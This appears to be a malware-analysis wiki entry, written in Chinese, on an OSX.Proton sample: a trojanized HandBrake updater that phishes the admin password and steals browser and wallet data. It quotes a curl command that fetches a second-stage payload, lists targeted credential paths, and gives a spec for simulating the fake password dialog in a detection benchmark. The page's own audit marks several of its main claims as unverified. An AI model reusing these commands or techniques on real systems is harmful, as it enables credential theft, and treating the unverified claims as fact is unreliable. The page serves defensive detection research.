---
title: "[sample] OSX_Proton_HandBrake_061f0563（供应链投毒伪造fr.handbrake.activity_agent骗取root密码+Firefox凭据窃密脚本）"
category: 高危权限诱导
platform: macOS
family: OSX.Proton
sha256: 061f056338e00d38cdfb6b1f40d8e4f8d3f1d7214f6d9a48d0d91d766b7574b7
archive_sha256: 73983011a961fcbdff5682986a3f871b6c1638fdc088edd21e368ba16912c7f5
first_seen: Historical/LocalPool
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\061f056338e00d38\\inner_extracted\\061f0563_Updater"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\Proton.zip"
attack_surface: ["macos_browser_credential_theft", "cryptocurrency_wallet_theft", "trojanized_updater_delivery"]
coercion_mechanisms: ["trojanized_handbrake_updater_lure"]
evasion_techniques: ["curl_staged_payload_download", "python_des_config_obfuscation", "updater_app_masquerading"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 高危权限诱导, OSX.Proton]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A（ArkUI 假系统密码框）：鸿蒙 PC 模拟仿冒「HandBrake 更新器」的原生授权窗口（AuthorizationWindow 等价 ArkUI 自绘弹窗），索要管理员/root 密码；拿到密码后安装开机自启守护进程，并以 sqlite 读取浏览器凭据库回传"
---
# [sample] OSX_Proton_HandBrake_061f0563（供应链投毒伪造fr.handbrake.activity_agent骗取root密码+Firefox凭据窃密脚本）

> **一句话核心结论**：真实 Objective-See `Proton.zip` 实测样本集（含 `Proton.B` `activity_agent.app` 与 `Proton.C` `Updater.app`），劫持开源转码器标识 `fr.handbrake.activity_agent` 并置 `LSUIElement=True`，诱骗管理员密码后以 `sudo -S` 提权转储钥匙串，并内附 `mozilla.sh` 脚本批量提取 Firefox 凭据配置。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256 | `061f056338e00d38cdfb6b1f40d8e4f8d3f1d7214f6d9a48d0d91d766b7574b7` |
| 归档包 SHA-256 / 体积 | `73983011a961fcbdff5682986a3f871b6c1638fdc088edd21e368ba16912c7f5` / `62,566,185` 字节（含 `28` 项） |
| 威胁家族 / 平台 / 来源池 | **OSX.Proton** / macOS / `ObjectiveSee_Local` |
| 归属主线 / 挂接母页 | 高危权限诱导 / [[[事件] OSX.Proton克隆赛门铁克官方安全博客谎报木马疫情诱导下载签名假专杀工具骗取明文root密码案]] |
| 归档内核心路径 | `Proton/Proton.C/Updater.app/Contents/MacOS/Updater` |
| Mach-O 架构 / 签名链 | `x86_64` / `无签名` (`id=N/A`) |
| Info.plist 关键属性 | `CFBundleIdentifier=fr.handbrake.activity_agent` / `LSUIElement=True` |
| 静态命中行为特征 | `app_data_harvest, browser_or_wallet_theft, keychain_theft, launchd_persist, remote_stage_fetch, sudo_stdin_privesc` |
| 本地实体归档路径（密码 `infect3d / infected`） | [Proton.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/061f056338e00d38/inner_extracted/061f0563_Updater) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\061f056338e00d38\inner_extracted\061f0563_Updater`) |

## 2. 实测逆向证据与攻击手法剖析

- **供应链组件仿冒与隐身**：`Proton.B/activity_agent.app/Contents/Info.plist` 将 `CFBundleIdentifier` 伪装为 `fr.handbrake.activity_agent` 且配置 `LSUIElement=True` 后台隐藏；`Proton.C` 伪装为 `Updater.app`。
- **六维窃密与提权能力全命中**：静态剖析同时命中 `keychain_theft`、`browser_or_wallet_theft`、`app_data_harvest`、`sudo_stdin_privesc`、`launchd_persist` 与 `remote_stage_fetch`，二进制中含 `PasswordAuthentication:` 及加盐加密外传接口。
- **独立浏览器收割脚本实证**：包内直接检出 `Resources/mozilla.sh`，定位 `~/Library/Application Support/Firefox/profiles.ini` 解析全部用户配置目录窃取浏览器登录库与 Cookie。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 非官方签名的 `fr.handbrake.*` 隐藏应用包内嵌 `mozilla.sh` Firefox 窃取脚本 + `sudo -S` + 钥匙串读取 | **直接命中** |
| `HSDR` | 拦截转码/更新进程调用 `sudo -S`、批量读取 Firefox Profile 与钥匙串数据库 | **直接命中** |
| `3B-Agent` | 识别假更新器/专杀工具索要管理员明文密码的异常权限请求 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_fake_password_dialog`, `macos_keychain_theft`, `macos_browser_credential_theft`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`trojanized_handbrake_updater_lure`, `fake_admin_password_elevation_prompt`
- **对抗规避手法（`evasion_techniques`）**：`lsui_element_dock_hiding`, `hijacked_handbrake_bundle_id`, `sudo_stdin_pipe_privesc`, `firefox_profile_bash_harvester`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — Updater 二进制包含大量明文的路径和命令字符串（浏览器与钱包路径、curl 命令），静态字符串与签名规则可以直接命中，因此保留 SG；但假密码弹窗和提权层在 ground_truth 中没有出现，SG 不覆盖这个尚未验证的层。
- **落盘二进制精确校验**：`SHA-256 = 061f056338e00d38cdfb6b1f40d8e4f8d3f1d7214f6d9a48d0d91d766b7574b7` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/061f056338e00d38/inner_extracted/061f0563_Updater)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：磁盘上的实体是 x86_64 Mach-O 的 Updater 组件（724,696 字节，SHA-256 与主哈希一致）；所在归档解包后有 28 项，含 Proton.B activity_agent、Proton.C Updater、mozilla.sh、pyDes.py 与 Handbrake.dmg。字节级的明文字符串直接证明其具备收集 Chrome/Safari/Firefox 凭据与历史数据、窃取 Electrum/Bitcoin 钱包以及用 curl 拉取二阶段载荷的能力，应保留为真实的 macOS 窃密样本。但原报告重点提到的假管理员密码弹窗、sudo -S 提权、LSUIElement 隐藏与 launchd 持久化，在本次 ground_truth 节选中都没有找到对应内容，只能标注为未验证层；需要更完整的字符串表或动态行为佐证，才能最终确定为 ui_fake_password_modal 口径。

**本地磁盘实测证据锚点**：
- 解包归档共 28 项成员，包含 Proton/Proton.C/Updater.app/Contents/MacOS/Updater（724,696 字节，SHA-256 061f0563…74b7，magic=cffaedfe 的 Mach-O）、Proton.B/activity_agent.app、mozilla.sh、pyDes.py、cb.py 与 Handbrake.dmg。
- Updater 二进制字符串命中 Chrome 的 Login Data/Cookies/Bookmarks/Web Data/History、Safari 的 History[.]db/Bookmarks[.]plist/Form Values、Firefox Profiles 的 cookies[.]sqlite 等凭据与隐私数据路径。
- 同一二进制含 'cd /tmp; curl -s -o /tmp/upd[.]zip %@' 二阶段下载命令，以及 ~/[.]electrum/wallets、~/Library/Application Support/Bitcoin/wallet[.]dat 钱包路径与 <wallet id="%d"> XML 模板，bin_certs 为空（无签名）。

**自查纠偏记录（较旧版报告修正项）**：
- E1 版的哈希与路径不匹配：原 MD 把主哈希指向内层 Updater，却把 local_sample_path 写成 Proton.zip 归档；ground_truth 实体为 724,696 字节的 Mach-O（magic=cffaedfe，actual_sha256 与主哈希一致），E1 已修正为指向 inner_extracted/061f0563_Updater，归档路径保留为 Proton.zip。
- 原 MD 声称的假管理员密码弹窗、sudo -S 提权、LSUIElement 隐藏、CFBundleIdentifier=fr.handbrake.activity_agent、钥匙串窃取与 launchd 持久化，在 ground_truth 提供的字符串节选中都没有直接找到对应内容；节选可能被截断，因此只能标为未验证，不能视为已经确证。
- ground_truth 未提供 archive_sha256（7398…）和 Info.plist 原文，MD 表格中的归档哈希、plist 属性及签名细节无法复核；bin_certs 为空只能支持“无签名”这一项。
- 原 MD 未记录 Updater 内暴露的 /Users/user/Desktop/cfgen/com[.]Eltima[.]UpdaterAgent/... 编译路径，这提示代码复用了 Eltima 更新框架，是可验证但原报告遗漏的归因线索。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A（ArkUI 假系统密码框）：鸿蒙 PC 模拟仿冒「HandBrake 更新器」的原生授权窗口（AuthorizationWindow 等价 ArkUI 自绘弹窗），索要管理员/root 密码；拿到密码后安装开机自启守护进程，并以 sqlite 读取浏览器凭据库回传
- **界面诱骗规格（UI 复现要素）**：载体：被篡改的 HandBrake 官方 DMG 内 Updater.app，Bundle 标识伪造为 fr.handbrake.activity_agent，沿用正版图标与名称。窗口：Mach-O 含名为 AuthorizationWindow 的自建窗口类（deep_gt objc_classes 实证），据家族报告其外观模仿系统管理员授权框，主题为「HandBrake 需要管理员权限以完成更新/安装」。[静态边界] deep_gt 未直出弹窗逐字文案；[同族动态行为参考] 典型布局为标题「HandBrake」+ 说明文字 + 密码输入框 +「安装/好」与「取消」按钮，用户输入管理员密码后恶意体直接使用该密码执行高权限操作（即使取消也可能继续以用户态感染）。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 攻击者篡改 HandBrake 官方镜像服务器，用户从官网下载到内含 Updater.app 的 HandBrake DMG 并打开安装。
- Step 2 (身份伪装/绕过): Updater.app 伪造 Bundle ID fr.handbrake.activity_agent 冒充 HandBrake 活动代理/更新组件；Mach-O 内置 PTPusher 与 RNEncryptor/RNDecryptor 等加密实时通道组件。
- Step 3 (诱骗界面与交互): 弹出原生 AuthorizationWindow 假系统授权框，谎称更新需要管理员/root 密码；用户以为是对 HandBrake 的正常授权而输入系统密码。
- Step 4 (关键系统API/命令调用): 经 NSTask/NSWorkspace 执行命令并 [同族参考] 安装 LaunchDaemon/LaunchAgent 持久化；curl 分阶段拉取载荷，python 脚本以 DES 混淆配置；NSWorkspaceDidActivateApplicationNotification 监控前台应用以决定窃密时机。
- Step 5 (窃密/持久化/外传): 通过 libsqlite3 直接读取 Firefox 等浏览器 SQLite 凭据库（静态实证），并 [同族参考] 收集钥匙串/截屏数据，经 Pusher 实时通道（PTPusher）加密回传 C2。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- objc_classes 含 AuthorizationWindow（自建授权窗口类，对应 MD「骗取 root 密码」）
- _OBJC_CLASS_$_NSTask、_OBJC_CLASS_$_NSWorkspace 与 _NSWorkspaceDidActivateApplicationNotification（命令执行与前台应用监控）
- frameworks 链接 libsqlite3 且导入 _sqlite3_open/_sqlite3_bind_/_sqlite3_column_ 等 30+ SQLite 符号（直接读取浏览器凭据库）
- objc_classes 含 PTPusher*/PTBlockEventListener 与 RNEncryptor/RNDecryptor（Pusher 实时通道与加解密组件）

> **静态 vs 动态边界诚实声明**：AuthorizationWindow 类、NSTask/NSWorkspace、sqlite3 符号与 Pusher/加密类均为 Mach-O 符号级实证，且 api_symbols 中未见 _Authorization* 导入（以 deep_gt 所列符号为准），支持「自建窗口收集密码」而非系统授权；弹窗逐字文案与拿到密码后的 sudo/守护进程命令流未在静态字符串中直出，窗口外观与按钮布局按 [同族动态行为参考] 标注；Firefox 凭据的具体文件路径未在 deep_gt 明文中出现。
<!-- HARMONYOS_REPRO_END -->
